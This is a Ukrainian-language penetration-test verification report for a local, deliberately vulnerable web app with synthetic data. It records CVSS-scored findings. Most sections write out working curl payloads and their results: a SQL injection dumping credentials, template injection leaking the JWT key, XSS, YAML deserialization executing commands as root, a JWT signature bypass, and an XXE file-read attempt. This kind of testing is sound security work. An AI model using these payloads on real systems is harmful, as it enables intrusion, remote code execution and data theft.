# Ручна перевірка вразливостей (етап 3)

Усі перевірки виконано над власним стендом на 127.0.0.1:8080; дані синтетичні.
Підтверджено п'ять вразливостей. Кандидат T-30 (XXE) перевірено, але не підтверджено.

## Підготовка: дійсний токен адміністратора

Облікові дані admin / admin123 задано відкритим текстом у коді (app.py).

```bash
TOKEN=$(curl -s -D - -o /dev/null -X POST http://127.0.0.1:8080/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123"}' \
  | awk 'tolower($1)=="authorization:"{print $2}' | tr -d '\r')
```

## V1. SQL-ін'єкція у /search (CWE-89, T-28)

```bash
curl -s -X POST http://127.0.0.1:8080/search -H "Authorization: $TOKEN" \
  -H 'Content-Type: application/json' \
  -d "{\"search\": \"' UNION SELECT username, password, id FROM user -- \"}"
```

Результат: `[["admin","admin123",1]]` – повернуто рядок таблиці `user`.
CVSS 6.5, вектор AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N.

## V2. Ін'єкція в шаблон у обробнику 404 (CWE-1336, T-10)

```bash
curl -gs 'http://127.0.0.1:8080/{{4*3}}'      # -> <h3>http://127.0.0.1:8080/12</h3>
curl -gs 'http://127.0.0.1:8080/{{config}}'   # -> дамп конфігурації, зокрема SECRET_KEY_HMAC='secret'
```

Результат: вираз Jinja2 обчислено на сервері (12); через {{config}} розкрито ключ
підпису JWT. CVSS 9.8, вектор AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H.

## V3. Відображений XSS у обробнику 404 (CWE-79, T-25)

У браузері відкрито:

```
http://127.0.0.1:8080/<script>alert(document.domain)</script>
```

Результат: браузер виконав сценарій (alert з 127.0.0.1) – адресу відображено в HTML
без екранування. CVSS 6.1, вектор AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N.

## V4. Небезпечна десеріалізація YAML у /yaml_hammer (CWE-502, T-14)

Файл `rce_test.yml`:

```
!!python/object/apply:subprocess.check_output [["id"]]
```

```bash
curl -s -X POST http://127.0.0.1:8080/yaml_hammer -F "file=@rce_test.yml"
```

Результат: у відповіді `"uid=0(root) gid=0(root) groups=0(root)"` – команду виконано
на сервері від імені root. CVSS 9.8, вектор AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H.

## V5. JWT без перевірки підпису та IDOR у /get/<id> (CWE-347, CWE-639, T-09, T-11)

Токен підписано навмисно неправильним ключем (insecure_verify викликає
jwt.decode(token, verify=False)).

```bash
curl -s http://127.0.0.1:8080/get/1 -H "Authorization: <токен з неправильним підписом>"
```

Результат: токен прийнято, повернуто запис клієнта 1 з номером картки
6011759770900640. CVSS 7.5, вектор AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N.

## Кандидат T-30 (XXE у /xxe_uploader, CWE-611) – не підтверджено

Завантаження DOCX із зовнішньою сутністю (`file:///etc/hostname`) повернуло порожнє
поле: парсер python-docx 0.8.5 на цьому стенді зовнішню сутність не розв'язав.
Загрозу залишено в моделі як незапідтверджену.
